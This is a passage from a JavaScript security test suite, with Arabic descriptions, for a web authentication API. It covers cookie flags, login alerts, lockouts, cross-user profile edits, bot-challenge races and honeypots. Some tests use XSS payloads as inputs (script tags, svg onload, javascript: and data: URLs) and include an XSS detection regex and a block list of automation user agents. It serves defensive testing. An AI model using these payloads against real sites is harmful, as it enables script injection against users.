      const ownAvail = await req(base, 'GET', `/api/auth/check-availability?email=${encodeURIComponent(suEmU.user.email)}`, undefined, {
        Cookie: suEmU.cookie,
        'x-handshake-token': ownHs.json?.handshakeToken || ''
      });
      const indepAvail = await req(base, 'GET', `/api/auth/check-availability?username=${encodeURIComponent(gBase.user.username)}&email=${encodeURIComponent(`indep_free_${runId}@gmail.com`)}`, undefined, {
        'x-handshake-token': ownHs.json?.handshakeToken || ''
      });
      record('1.11', 1,
        ownAvail.status === 200 && ownAvail.json?.emailTaken === false &&
        indepAvail.status === 200 && indepAvail.json?.usernameTaken === true && indepAvail.json?.emailTaken === false && indepAvail.json?.available === false,
        'عدم تعارض البريد مع نفسه عند فحص المالك لبريده واستقلالية نتيجة اسم المستخدم المحجوز عن البريد المتاح',
        `status=${ownAvail.status}, selfEmailTaken=${ownAvail.json?.emailTaken}, indep=${indepAvail.json?.usernameTaken}/${indepAvail.json?.emailTaken}/${indepAvail.json?.available}`);
    
      // 2.60 Local HTTP cookie attributes (HttpOnly, Path=/, SameSite=Lax, no Partitioned)
      const localLogin = await req(base, 'POST', '/api/auth/login', {
        identifier: suEmU.user.username,
        password: 'EmSu#Password1'
      });
      const localSc = getAllSetCookies(localLogin.res).find(c => c.startsWith('sc_session=')) || '';
      record('2.60', 2,
        localSc.includes('HttpOnly') && localSc.includes('Path=/') && localSc.includes('SameSite=Lax') && !localSc.includes('Partitioned') && !localSc.includes('Secure'),
        'سمات كوكي الجلسة على اتصال HTTP المحلي (HttpOnly, Path=/, SameSite=Lax بدون Partitioned أو Secure)',
        localSc.split(';').slice(1).join(';').trim());
    
      // 2.15 / 2.47 New-device login security alert email (Arabic, English, HTML escape, UTC, no old 2FA advice, repeat skip, retired skip)
      const alUser = await registerApiUser(base, {
        displayName: 'Alert User',
        username: `al_<x>_${runId}`.replace('<x>', 'u'),
        email: `alert_${runId}@gmail.com`,
        password: 'Alert#Password1'
      });
      const alNewDevAr = await req(base, 'POST', '/api/auth/login', {
        identifier: alUser.user.username,
        password: 'Alert#Password1',
        lang: 'ar'
      }, {
        'x-live-test-secret': TEST_SECRET,
        'x-inspect-security-alert': 'true',
        'User-Agent': 'NewDeviceBrowserAr/1.0',
        'X-Forwarded-For': '203.0.113.<script>alert(1)</script>'
      });
      const alRepeatSame = await req(base, 'POST', '/api/auth/login', {
        identifier: alUser.user.username,
        password: 'Alert#Password1',
        lang: 'ar'
      }, {
        'x-live-test-secret': TEST_SECRET,
        'x-inspect-security-alert': 'true',
        'User-Agent': 'NewDeviceBrowserAr/1.0',
        'X-Forwarded-For': '203.0.113.<script>alert(1)</script>'
      });
      const alNewDevEn = await req(base, 'POST', '/api/auth/login', {
        identifier: alUser.user.username,
        password: 'Alert#Password1',
        lang: 'en'
      }, {
        'x-live-test-secret': TEST_SECRET,
        'x-inspect-security-alert': 'true',
        'User-Agent': 'NewDeviceBrowserEn/2.0',
        'X-Forwarded-For': '198.51.100.42'
      });
      const arPrev = alNewDevAr.json?.securityAlertPreview || {};
      const enPrev = alNewDevEn.json?.securityAlertPreview || {};
      const arHtml = String(arPrev.html || '');
      const enHtml = String(enPrev.html || '');
      record('2.15/2.47', 2,
        arPrev.wouldSend === true &&
        arHtml.includes(alUser.user.username) &&
        !arHtml.includes('<script>') &&
        arHtml.includes('&lt;script&gt;') &&
        arHtml.includes('UTC') &&
        !/2FA|قفل التطبيق/i.test(arHtml) &&
        alRepeatSame.json?.securityAlertPreview?.wouldSend === false &&
        alRepeatSame.json?.securityAlertPreview?.skippedReason === 'known_device' &&
        enPrev.wouldSend === true &&
        enHtml.includes('198.51.100.42') &&
        enHtml.includes('UTC') &&
        !/2FA|app lock/i.test(enHtml),
        'تنبيه الدخول من جهاز جديد (عربي/إنجليزي، تعقيم HTML، توقيت UTC، عدم التكرار لنفس الجهاز، وغياب نصيحة 2FA القديمة)',
        `ar=${arPrev.wouldSend}, escaped=${arHtml.includes('&lt;script&gt;')}, repeat=${alRepeatSame.json?.securityAlertPreview?.skippedReason}, en=${enPrev.wouldSend}`);
    
      // 2.6 Explicit rejection of login with old replaced email
      const r26 = await registerVerifiedApiUser(base, {
        displayName: 'RetiredLogin',
        username: `r26_${runId}`,
        email: `r26_old_${runId}@gmail.com`,
        password: 'R26#StrongPassword1'
      }, { 'X-Forwarded-For': '198.51.100.200' });
      const r26NewEmail = `r26_new_${runId}@gmail.com`;
      const r26Send = await req(base, 'POST', '/api/auth/send-email-change-otp', {
        newEmail: r26NewEmail,
        password: 'R26#StrongPassword1'
      }, { Cookie: r26.cookie, 'x-live-test-secret': TEST_SECRET, 'X-Forwarded-For': '198.51.100.200' });
      const r26Ver = await req(base, 'POST', '/api/auth/verify-email-change', {
        newEmail: r26NewEmail,
        otpCode: r26Send.json?.devPreviewCode || ''
      }, { Cookie: r26.cookie, 'X-Forwarded-For': '198.51.100.200' });
      const r26OldLogin = await req(base, 'POST', '/api/auth/login', {
        identifier: `r26_old_${runId}@gmail.com`,
        password: 'R26#StrongPassword1'
      }, { 'X-Forwarded-For': '198.51.100.201' });
      const r26NewLogin = await req(base, 'POST', '/api/auth/login', {
        identifier: r26NewEmail,
        password: 'R26#StrongPassword1'
      }, { 'X-Forwarded-For': '198.51.100.201' });
      record('2.6', 2,
        r26Send.status === 200 && r26Ver.status === 200 && r26OldLogin.status === 401 && r26NewLogin.status === 200,
        'رفض الدخول بالإيميل القديم المستبدل وقبول الإيميل الجديد فقط',
        `send=${r26Send.status}, ver=${r26Ver.status}, old=${r26OldLogin.status}, new=${r26NewLogin.status}`);
    
      // 2.7 Deleted account login rejected both BEFORE and with old password AFTER re-registration
      const r27 = await registerVerifiedApiUser(base, {
        displayName: 'DelReReg',
        username: `r27_${runId}`,
        email: `r27_${runId}@gmail.com`,
        password: 'R27#OldPassword1'
      }, { 'X-Forwarded-For': '198.51.100.202' });
      const r27OtpReq = await req(base, 'POST', '/api/auth/delete-account/request-otp', {
        userId: r27.user.id,
        password: 'R27#OldPassword1'
      }, { 'x-live-test-secret': TEST_SECRET, 'X-Forwarded-For': '198.51.100.202' });
      const r27Del = await req(base, 'POST', '/api/auth/delete-account', {
        userId: r27.user.id,
        password: 'R27#OldPassword1',
        otpCode: r27OtpReq.json?.devPreviewCode || ''
      }, { 'X-Forwarded-For': '198.51.100.202' });
      const r27Before = await req(base, 'POST', '/api/auth/login', {
        identifier: r27.user.username,
        password: 'R27#OldPassword1'
      }, { 'X-Forwarded-For': '198.51.100.202' });
      const r27ReReg = await registerApiUser(base, {
        displayName: 'DelReRegNew',
        username: r27.user.username,
        email: r27.user.email,
        password: 'R27#NewPassword2'
      }, { 'X-Forwarded-For': '198.51.100.203' });
      const r27AfterOldPw = await req(base, 'POST', '/api/auth/login', {
        identifier: r27.user.username,
        password: 'R27#OldPassword1'
      }, { 'X-Forwarded-For': '198.51.100.202' });
      const r27AfterNewPw = await req(base, 'POST', '/api/auth/login', {
        identifier: r27.user.username,
        password: 'R27#NewPassword2'
      }, { 'X-Forwarded-For': '198.51.100.202' });
      record('2.7', 2,
        r27Del.status === 200 && r27Before.status === 401 && r27ReReg.status === 201 &&
        r27ReReg.user?.id !== r27.user.id && r27AfterOldPw.status === 401 && r27AfterNewPw.status === 200,
        'رفض الدخول لحساب محذوف قبل إعادة التسجيل وبكلمة السر القديمة بعد إعادة التسجيل',
        `del=${r27Del.status}, before=${r27Before.status}, newId=${r27ReReg.user?.id !== r27.user.id}, oldAfter=${r27AfterOldPw.status}, newAfter=${r27AfterNewPw.status}`);
    
      // 2.45 update-profile exact-ID mismatch (403), missing password (403), and password throttle (429)
      const r45a = await registerApiUser(base, { displayName: 'UpA', username: `r45a_${runId}`, email: `r45a_${runId}@gmail.com`, password: 'R45#StrongPassword1' }, { 'X-Forwarded-For': '198.51.100.204' });
      const r45b = await registerApiUser(base, { displayName: 'UpB', username: `r45b_${runId}`, email: `r45b_${runId}@gmail.com`, password: 'R45#StrongPassword1' }, { 'X-Forwarded-For': '198.51.100.205' });
      const r45CrossUid = await req(base, 'POST', '/api/auth/update-profile', { userId: r45b.user.id, displayName: 'Hijack' }, { Cookie: r45a.cookie });
      const r45CrossId = await req(base, 'POST', '/api/auth/update-profile', { id: r45b.user.id, displayName: 'Hijack2' }, { Cookie: r45a.cookie });
      const r45bAfterCross = await req(base, 'GET', `/api/users/${encodeURIComponent(r45b.user.id)}`);
      const r45NoPw = await req(base, 'POST', '/api/auth/update-profile', { username: `r45a_new_${runId}` }, { Cookie: r45a.cookie });
      const r45Attempts = [];
      for (let i = 0; i < 5; i++) {
        r45Attempts.push(await req(base, 'POST', '/api/auth/update-profile', { username: `r45a_try_${runId}`, currentPassword: 'WrongPassword!' }, { Cookie: r45a.cookie, 'X-Forwarded-For': `198.51.100.${210 + i}` }));
      }
      const r45Locked = r45Attempts.slice(0, 4).every(r => r.status === 401 && r.json?.invalidPassword === true) && r45Attempts[4].status === 429 && r45Attempts[4].json?.rateLimitExceeded === true;
      const r45bUnchanged = r45bAfterCross.status === 200 && r45bAfterCross.json?.displayName === r45b.user.displayName;
      record('2.45', 2,
        r45CrossUid.status === 403 && !r45CrossUid.json?.isBot &&
        r45CrossId.status === 403 && !r45CrossId.json?.isBot &&
        r45bUnchanged &&
        r45NoPw.status === 403 && r45NoPw.json?.requiresPassword === true && r45Locked,
        'ضوابط update-profile للمطابقة الدقيقة للمعرّف وعدم تعديل الضحية وإلزام كلمة السر وقفل المحاولة الـ 5 بالضبط',
        `crossUid=${r45CrossUid.status}/bot=${Boolean(r45CrossUid.json?.isBot)}, crossId=${r45CrossId.status}/bot=${Boolean(r45CrossId.json?.isBot)}, victimUnchanged=${r45bUnchanged}, noPw=${r45NoPw.status}/${r45NoPw.json?.requiresPassword}, attempts=${r45Attempts.map(r => r.status).join(',')}`);
    
      // 2.46 Explicit progressive backoff curve, lockout, and clearing only successful user's fail target
      const r46Vic = await registerApiUser(base, { displayName: 'BfVic', username: `r46v_${runId}`, email: `r46v_${runId}@gmail.com`, password: 'R46#VictimPass1' }, { 'X-Forwarded-For': '198.51.100.218' });
      const r46Atk = await registerApiUser(base, { displayName: 'BfAtk', username: `r46a_${runId}`, email: `r46a_${runId}@gmail.com`, password: 'R46#AttackerPass1' }, { 'X-Forwarded-For': '198.51.100.219' });
      const r46Fails = [];
      for (let i = 1; i <= 5; i++) {
        r46Fails.push(await req(base, 'POST', '/api/auth/login', { identifier: r46Vic.user.username, password: 'Wrong' }, { 'X-Forwarded-For': '198.51.100.220' }));
      }
      const r46AtkPreFail = await req(base, 'POST', '/api/auth/login', { identifier: r46Atk.user.username, password: 'Wrong' }, { 'X-Forwarded-For': '198.51.100.220' });
      const r46AtkOk = await req(base, 'POST', '/api/auth/login', { identifier: r46Atk.user.username, password: 'R46#AttackerPass1' }, { 'X-Forwarded-For': '198.51.100.220' });
      const r46AtkPostFail = await req(base, 'POST', '/api/auth/login', { identifier: r46Atk.user.username, password: 'Wrong' }, { 'X-Forwarded-For': '198.51.100.220' });
      const r46VicAfter = await req(base, 'POST', '/api/auth/login', { identifier: r46Vic.user.username, password: 'R46#VictimPass1' }, { 'X-Forwarded-For': '198.51.100.220' });
      const b2 = Number(r46Fails[1].json?.backoffSeconds || 0);
      const b3 = Number(r46Fails[2].json?.backoffSeconds || 0);
      record('2.46', 2,
        r46Fails[0].status === 401 && r46Fails[1].json?.requiresCaptcha === true && b2 >= 1 && b3 > b2 &&
        r46Fails[4].status === 429 && r46Fails[4].json?.locked === true && r46AtkPreFail.status === 401 && r46AtkOk.status === 200 &&
        r46AtkPostFail.status === 401 && r46AtkPostFail.json?.requiresCaptcha === false && r46VicAfter.status === 429 && r46VicAfter.json?.locked === true,
        'التأخير التصاعدي والقفل وتصفية فشل المستخدم الناجح فقط في تسجيل الدخول',
        `b2=${b2}s, b3=${b3}s, f5=${r46Fails[4].status}, atk=${r46AtkPreFail.status}->${r46AtkOk.status}->${r46AtkPostFail.status}/${r46AtkPostFail.json?.requiresCaptcha}, vic=${r46VicAfter.status}`);
    
      // 2.55 Recursive/nested XSS & dangerous protocol sanitization in update-profile
      const r55 = await req(base, 'POST', '/api/auth/update-profile', {
        displayName: '<scr<script>ipt>alert(1)</scr</script>ipt>SafeName',
        bio: '<svg onload=alert(1)>javajavascript:script:alert(1) vbscript:msgbox(1) data:text/html,<iframe src=x></iframe>CleanBio'
      }, { Cookie: r45b.cookie });
      const r55Me = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: r45b.cookie });
      const cleanDn = String(r55Me.json?.user?.displayName || '');
      const cleanBio = String(r55Me.json?.user?.bio || '');
      const hasXss = /<script|<svg|<iframe|onload=|javascript:|vbscript:|data\s*:\s*text\/html/i.test(cleanDn + ' ' + cleanBio);
      record('2.55', 2,
        r55.status === 200 && cleanDn.includes('SafeName') && cleanBio.includes('CleanBio') && !hasXss,
        'التطهير المتكرر للنصوص من XSS والبروتوكولات الخبيثة داخل الملف الشخصي',
        `dn=${JSON.stringify(cleanDn)}, hasXss=${hasXss}`);
    
      // 2.56 Prefix collision resistance in /api/auth/me (token suffix/prefix & similar userIds)
      const rawSessTok = r45b.cookie.split('=').slice(1).join('=');
      const meWithSuffix = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: `sc_session=${rawSessTok}EXTRA` });
      const meWithPrefix = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: `sc_session=${rawSessTok.slice(0, Math.max(8, rawSessTok.length - 4))}` });
      const meOtherUid = await req(base, 'GET', `/api/auth/me?userId=${encodeURIComponent(r45b.user.id + '2')}`, undefined, { Cookie: r45b.cookie });
      record('2.56', 2,
        meWithSuffix.status === 401 && meWithPrefix.status === 401 && meOtherUid.status === 403,
        'منع تصادم بادئات التوكن والمعرّفات في /api/auth/me',
        `suffix=${meWithSuffix.status}, prefix=${meWithPrefix.status}, otherUid=${meOtherUid.status}`);
    
      // 2.61 DisplayName spoofing of another user's username cannot hijack login
      const r61Target = await registerApiUser(base, { displayName: 'RealTarget', username: `r61tgt_${runId}`, email: `r61t_${runId}@gmail.com`, password: 'R61#TargetPass1' }, { 'X-Forwarded-For': '198.51.100.221' });
      const r61Spoof = await registerApiUser(base, { displayName: r61Target.user.username, username: `r61sp_${runId}`, email: `r61s_${runId}@gmail.com`, password: 'R61#SpoofPass1' }, { 'X-Forwarded-For': '198.51.100.222' });
      const r61Hijack = await req(base, 'POST', '/api/auth/login', { identifier: r61Target.user.username, password: 'R61#SpoofPass1' }, { 'X-Forwarded-For': '198.51.100.225' });
      const r61UniqueDn = await registerApiUser(base, { displayName: `UniqueDisplay_${runId}`, username: `r61ud_${runId}`, email: `r61u_${runId}@gmail.com`, password: 'R61#UniquePass1' }, { 'X-Forwarded-For': '198.51.100.223' });
      const r61DnOnly = await req(base, 'POST', '/api/auth/login', { identifier: r61UniqueDn.user.displayName, password: 'R61#UniquePass1' }, { 'X-Forwarded-For': '198.51.100.226' });
      record('2.61', 2,
        r61Spoof.status === 201 && r61Hijack.status === 401 && r61DnOnly.status === 401,
        'منع انتحال اسم المستخدم عبر الاسم المعروض ورفض الدخول بالاسم المعروض فقط',
        `spoofReg=${r61Spoof.status}, hijack=${r61Hijack.status}, dnOnly=${r61DnOnly.status}`);
    
      // 5.27 Separate changepw_old throttle scope & absence of passwordHash in response
      const r527a = await registerApiUser(base, { displayName: 'CpwA', username: `r527a_${runId}`, email: `r527a_${runId}@gmail.com`, password: 'R527#StrongPass1' }, { 'X-Forwarded-For': '198.51.100.227' });
      const r527b = await registerApiUser(base, { displayName: 'CpwB', username: `r527b_${runId}`, email: `r527b_${runId}@gmail.com`, password: 'R527#StrongPass1' }, { 'X-Forwarded-For': '198.51.100.228' });
      const r527Attempts = [];
      for (let i = 0; i < 5; i++) {
        r527Attempts.push(await req(base, 'POST', '/api/auth/change-password', {
          oldPassword: 'WrongOldPassword!',
          newPassword: 'R527#NewStrongPass2',
          confirmPassword: 'R527#NewStrongPass2'
        }, { Cookie: r527a.cookie, 'X-Forwarded-For': `198.51.100.${230 + i}` }));
      }
      const r527Locked = r527Attempts.slice(0, 4).every(r => r.status === 401 && String(r.json?.message || '').includes('غير صحيحة')) && r527Attempts[4].status === 429 && r527Attempts[4].json?.rateLimitExceeded === true;
      const r527bOk = await req(base, 'POST', '/api/auth/change-password', {
        oldPassword: 'R527#StrongPass1',
        newPassword: 'R527#NewStrongPass2',
        confirmPassword: 'R527#NewStrongPass2'
      }, { Cookie: r527b.cookie });
      record('5.27', 5,
        r527Locked && r527bOk.status === 200 &&
        !('passwordHash' in (r527bOk.json?.user || {})) && !('password' in (r527bOk.json?.user || {})),
        'عزل قفل كلمة السر القديمة لكل مستخدم في change-password وغياب passwordHash من الاستجابة',
        `aLocked=${r527Locked}, bOk=${r527bOk.status}, noHash=${!('passwordHash' in (r527bOk.json?.user || {}))}`);
    
      // 7.22 Separate delete throttle scopes (delotp_pwd vs delacc_pwd) & exact OTP flags
      const r722 = await registerVerifiedApiUser(base, { displayName: 'DelScopes', username: `r722_${runId}`, email: `r722_${runId}@gmail.com`, password: 'R722#StrongPass1' }, { 'X-Forwarded-For': '198.51.100.238' });
      const delOtpAttempts = [];
      for (let i = 0; i < 5; i++) {
        delOtpAttempts.push(await req(base, 'POST', '/api/auth/delete-account/request-otp', { userId: r722.user.id, password: 'Wrong' }, { 'X-Forwarded-For': `198.51.100.${240 + i}` }));
      }
      const delOtpLocked = delOtpAttempts.slice(0, 4).every(r => r.status === 401 && r.json?.invalidPassword === true) && delOtpAttempts[4].status === 429 && delOtpAttempts[4].json?.rateLimitExceeded === true;
      const delAccNotCrossLocked = await req(base, 'POST', '/api/auth/delete-account', { userId: r722.user.id, password: 'R722#StrongPass1' }, { 'X-Forwarded-For': '198.51.100.246' });
      const delAccMissingFlag = await req(base, 'POST', '/api/auth/delete-account', { userId: r722.user.id, password: 'R722#StrongPass1', otpCode: '111111' }, { 'X-Forwarded-For': '198.51.100.246' });
      record('7.22', 7,
        delOtpLocked &&
        delAccNotCrossLocked.status === 400 && delAccNotCrossLocked.json?.otpRequired === true &&
        delAccMissingFlag.status === 400 && delAccMissingFlag.json?.otpMissing === true,
        'فصل نطاقي تقييد كلمة السر (request-otp وdelete-account) والأعلام الدقيقة (otpRequired/otpMissing)',
        `otpReqLocked=${delOtpLocked}, notCrossLocked=${delAccNotCrossLocked.status}/${delAccNotCrossLocked.json?.otpRequired}, missing=${delAccMissingFlag.status}/${delAccMissingFlag.json?.otpMissing}`);
    
      // 7.29 OTP required ONLY when email is verified (unverified account deletes with password only)
      const r729Unver = await registerApiUser(base, { displayName: 'UnverDel', username: `r729u_${runId}`, email: `r729u_${runId}@gmail.com`, password: 'R729#StrongPass1' }, { 'X-Forwarded-For': '198.51.100.247' });
      const r729PreU = await req(base, 'POST', '/api/auth/delete-account/preflight', { userId: r729Unver.user.id });
      const r729DelU = await req(base, 'POST', '/api/auth/delete-account', { userId: r729Unver.user.id, password: 'R729#StrongPass1' });
      const r729Ver = await registerVerifiedApiUser(base, { displayName: 'VerDel', username: `r729v_${runId}`, email: `r729v_${runId}@gmail.com`, password: 'R729#StrongPass1' }, { 'X-Forwarded-For': '198.51.100.248' });
      const r729PreV = await req(base, 'POST', '/api/auth/delete-account/preflight', { userId: r729Ver.user.id });
      const r729DelVNoOtp = await req(base, 'POST', '/api/auth/delete-account', { userId: r729Ver.user.id, password: 'R729#StrongPass1' });
      record('7.29', 7,
        r729PreU.status === 200 && r729PreU.json?.requiresEmailOtp === false && r729DelU.status === 200 &&
        r729PreV.status === 200 && r729PreV.json?.requiresEmailOtp === true && r729DelVNoOtp.status === 400 && r729DelVNoOtp.json?.otpRequired === true,
        'شرط OTP للحذف يطبق على البريد الموثّق فقط بينما غير الموثّق يُحذف بكلمة السر',
        `unver=${r729PreU.json?.requiresEmailOtp}/${r729DelU.status}, ver=${r729PreV.json?.requiresEmailOtp}/${r729DelVNoOtp.status}`);
    
      // 1.56-auth Authenticated check-availability allows 30 checks / 10m from same IP (vs 12 for anonymous)
      const avAuthIp = { 'X-Forwarded-For': '198.51.100.233', 'User-Agent': 'AuthAvailUA/1.0' };
      const avHs1 = await req(base, 'POST', '/api/auth/handshake', {}, avAuthIp);
      const avHs2 = await req(base, 'POST', '/api/auth/handshake', {}, avAuthIp);
      const avResList = [];
      for (let i = 0; i < 31; i++) {
        const hsTok = i < 20 ? (avHs1.json?.handshakeToken || '') : (avHs2.json?.handshakeToken || '');
        const r = await req(base, 'GET', `/api/auth/check-availability?username=ava_${i}_${runId}`, undefined, {
          Cookie: prefA.cookie,
          'x-handshake-token': hsTok,
          ...avAuthIp
        });
        avResList.push(r);
      }
      record('1.56-auth', 1,
        avResList.slice(0, 30).every(r => r.status === 200) &&
        avResList[30].status === 429 && avResList[30].json?.requiresCaptcha === true,
        'حد فحص التوفر للمستخدم المسجّل (30/10 دقائق مقابل 12 للزائر مع requiresCaptcha)',
        `1st=${avResList[0].status}, 13th=${avResList[12].status}, 30th=${avResList[29].status}, 31st=${avResList[30].status}/${avResList[30].json?.requiresCaptcha}`);
    
      // 6.8-bot-edges IP mismatch, UA mismatch, and concurrent double-submit race on verify-bot-challenge
      const beIp1 = { 'X-Forwarded-For': '198.51.100.234', 'User-Agent': 'BotEdgeUA/1.0' };
      const beCh1 = await req(base, 'GET', '/api/auth/bot-challenge', undefined, beIp1);
      await sleep(650);
      const beDisk1 = JSON.parse(fs.readFileSync(path.join(DATA_DIR, 'auth_security_state.json'), 'utf8'));
      const beAns1 = beDisk1.botChallenges?.[beCh1.json?.challengeId]?.answer;
      const beIpMismatch = await req(base, 'POST', '/api/auth/verify-bot-challenge', {
        challengeId: beCh1.json?.challengeId,
        answer: String(beAns1),
        elapsedMs: 800,
        telemetry: { elapsedMs: 800, keystrokes: 2 }
      }, { 'X-Forwarded-For': '198.51.100.235', 'User-Agent': 'BotEdgeUA/1.0' });
    
      const beCh2 = await req(base, 'GET', '/api/auth/bot-challenge', undefined, { 'X-Forwarded-For': '198.51.100.236', 'User-Agent': 'BotEdgeUA/2.0' });
      await sleep(650);
      const beDisk2 = JSON.parse(fs.readFileSync(path.join(DATA_DIR, 'auth_security_state.json'), 'utf8'));
      const beAns2 = beDisk2.botChallenges?.[beCh2.json?.challengeId]?.answer;
      const beUaMismatch = await req(base, 'POST', '/api/auth/verify-bot-challenge', {
        challengeId: beCh2.json?.challengeId,
        answer: String(beAns2),
        elapsedMs: 800,
        telemetry: { elapsedMs: 800, keystrokes: 2 }
      }, { 'X-Forwarded-For': '198.51.100.236', 'User-Agent': 'DifferentUA/9.9' });
    
      const beCh3 = await req(base, 'GET', '/api/auth/bot-challenge', undefined, { 'X-Forwarded-For': '198.51.100.237', 'User-Agent': 'BotEdgeUA/3.0' });
      await sleep(650);
      const beDisk3 = JSON.parse(fs.readFileSync(path.join(DATA_DIR, 'auth_security_state.json'), 'utf8'));
      const beAns3 = beDisk3.botChallenges?.[beCh3.json?.challengeId]?.answer;
      const beRace = await Promise.all([
        req(base, 'POST', '/api/auth/verify-bot-challenge', { challengeId: beCh3.json?.challengeId, answer: String(beAns3), elapsedMs: 800, telemetry: { elapsedMs: 800, keystrokes: 2 } }, { 'X-Forwarded-For': '198.51.100.237', 'User-Agent': 'BotEdgeUA/3.0' }),
        req(base, 'POST', '/api/auth/verify-bot-challenge', { challengeId: beCh3.json?.challengeId, answer: String(beAns3), elapsedMs: 800, telemetry: { elapsedMs: 800, keystrokes: 2 } }, { 'X-Forwarded-For': '198.51.100.237', 'User-Agent': 'BotEdgeUA/3.0' })
      ]);
      const beAnswersOk = Number.isFinite(beAns1) && Number.isFinite(beAns2) && Number.isFinite(beAns3);
      record('6.8-bot-edges', 6,
        beAnswersOk &&
        beIpMismatch.status === 403 && beIpMismatch.json?.isBot === true && String(beIpMismatch.json?.message || '').includes('عدم تطابق الجلسة') &&
        beUaMismatch.status === 403 && beUaMismatch.json?.isBot === true && String(beUaMismatch.json?.message || '').includes('عدم تطابق الجلسة') &&
        beRace.filter(r => r.status === 200).length === 1 && beRace.filter(r => r.status === 403 && r.json?.isBot === true).length === 1,
        'حماية verify-bot-challenge ضد عدم تطابق IP/UA وضد سباق الإرسال المزدوج لنفس التحدي',
        `answersFinite=${beAnswersOk}, ipMm=${beIpMismatch.status}/${String(beIpMismatch.json?.message || '').includes('عدم تطابق الجلسة')}, uaMm=${beUaMismatch.status}/${String(beUaMismatch.json?.message || '').includes('عدم تطابق الجلسة')}, race=${beRace.map(r => `${r.status}/${r.json?.isBot ?? ''}`).join(',')}`);
    
      // 8.22-honeypots Honeypot traps on register-* and delete-account/* endpoints
      const hpTargets = [
        ['/api/auth/register-init', { hp_website: 'bot' }],
        ['/api/auth/register-resend-otp', { fax_number: 'bot' }],
        ['/api/auth/register-verify', { company_fax_number: 'bot' }],
        ['/api/auth/delete-account/preflight', { hp_website: 'bot' }],
        ['/api/auth/delete-account/request-otp', { fax_number: 'bot' }],
        ['/api/auth/delete-account', { company_fax_number: 'bot' }]
      ];
      const hpResList = await Promise.all(hpTargets.map(([ep, body]) => req(base, 'POST', ep, body)));
      record('8.22-honeypots', 8,
        hpResList.every(r => r.status === 403 && r.json?.isBot === true),
        'مصائد Honeypot على جميع مسارات التسجيل وحذف الحساب الستة',
        hpTargets.map(([ep], i) => `${ep.split('/').pop()}=${hpResList[i].status}`).join(', '));
    }
    
    async function runProdSuite(base, devBase) {
      // 1.50-prod Direct /api/auth/register disabled by default in production
      const prodLegReg = await req(base, 'POST', '/api/auth/register', { displayName: 'ProdLeg', username: `pl_${runId}`, email: `pl_${runId}@gmail.com`, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET });
      record('1.50-prod', 1, prodLegReg.status === 403 && prodLegReg.json?.error === 'LEGACY_REGISTER_DISABLED',
        'تعطيل التسجيل المباشر /api/auth/register افتراضياً في بيئة الإنتاج',
        `HTTP ${prodLegReg.status}/${prodLegReg.json?.error}`);
    
      // 1.6 Automation UAs (all 12 signatures) blocked on handshake in production
      const autoUas = [
        'curl/8.0.1', 'python-requests/2.31', 'Wget/1.21', 'Puppeteer/21',
        'Selenium/4.0', 'Playwright/1.40', 'HeadlessChrome/120', 'PhantomJS/2.1',
        'Scrapy/2.11', 'Go-http-client/2.0', 'axios/1.6', 'PostmanRuntime/7.36'
      ];
      const autoRes = await Promise.all(autoUas.map(ua => req(base, 'POST', '/api/auth/handshake', {}, { 'User-Agent': ua })));
      record('1.6-prod', 1, autoRes.every(r => r.status === 403 && r.json?.isBot === true),
        'حظر بصمات أدوات الأتمتة الـ 12 عند طلب Handshake في الإنتاج',
        `blocked=${autoRes.filter(r => r.status === 403 && r.json?.isBot === true).length}/${autoUas.length}`);
    
      // 1.8 Prod handshake quota = 8 checks
      const pIp = { 'X-Forwarded-For': '198.51.100.88' };
      const phs = await req(base, 'POST', '/api/auth/handshake', {}, pIp);
      const ptok = phs.json?.handshakeToken || '';
      const pChecks = [];
      for (let i = 0; i < 9; i++) {
        pChecks.push(await req(base, 'GET', `/api/auth/check-availability?username=prod_${i}_${runId}`, undefined, { 'x-handshake-token': ptok, ...pIp }));
      }
      record('1.8-prod', 1, pChecks.slice(0, 8).every(r => r.status === 200) && pChecks[8].status === 403 && pChecks[8].json?.quotaExceeded === true,
        'كوتا فحص التوفر في الإنتاج (8 فحوصات/تصريح والتاسع مرفوض 403)',
        `maxChecks=${phs.json?.maxChecks}, 1..8=${pChecks.slice(0, 8).every(r => r.status === 200)}, 9th=${pChecks[8].status}`);
    
      // 1.44 No OTP code leaked in production (verified user for send-reset-otp so it truly enters OTP generation/dispatch, unverified for send-verify-otp)
      const pReg = await registerApiUser(devBase, { displayName: 'ProdUser', username: `pu_${runId}`, email: `pu_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const pRstReg = await registerApiUser(devBase, { displayName: 'ProdResetUser', username: `purst_${runId}`, email: `purst_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const pRstUsers = JSON.parse(fs.readFileSync(path.join(DATA_DIR, 'users.json'), 'utf8'));
      const pRstIdx = pRstUsers.findIndex(u => u && u.id === pRstReg.user.id);
      if (pRstIdx >= 0) {
        pRstUsers[pRstIdx].isEmailVerified = true;
        fs.writeFileSync(path.join(DATA_DIR, 'users.json'), JSON.stringify(pRstUsers, null, 2), 'utf8');
      }
      const pLogin = await req(base, 'POST', '/api/auth/login', { identifier: pReg.user.username, password: 'StrongPassword#123' });
      const pCookie = extractCookie(pLogin.res, 'sc_session');
      const pOtp = await req(base, 'POST', '/api/auth/email/send-verify-otp', {}, { Cookie: pCookie });
      const pResetOtp = await req(base, 'POST', '/api/auth/send-reset-otp', { email: pRstReg.user.email });
      const noOtpLeaked = (r) => !r.json?.devPreviewCode && !r.json?.code && !r.json?.otpCode && !/\b\d{6}\b/.test(r.text || '');
      const pOtpEnteredDispatch = !pOtp.json?.alreadyVerified && (pOtp.status === 503 || (pOtp.status === 200 && pOtp.json?.cooldownSeconds > 0));
      const pResetEnteredDispatch = !String(pResetOtp.json?.message || '').includes('إذا كان البريد الإلكتروني مسجلاً وموثقاً') &&
        (pResetOtp.status === 503 || (pResetOtp.status === 200 && pResetOtp.json?.cooldownSeconds > 0));
      record('1.44-prod', 1,
        pLogin.status === 200 && pOtpEnteredDispatch && noOtpLeaked(pOtp) &&
        pResetEnteredDispatch && noOtpLeaked(pResetOtp),
        'عدم تسريب رمز OTP في استجابات send-verify-otp وsend-reset-otp ببيئة الإنتاج (200 أو 503)',
        `login=${pLogin.status}, verify=${pOtp.status}/disp=${pOtpEnteredDispatch}/leak=${!noOtpLeaked(pOtp)}, reset=${pResetOtp.status}/disp=${pResetEnteredDispatch}/leak=${!noOtpLeaked(pResetOtp)}`);
    
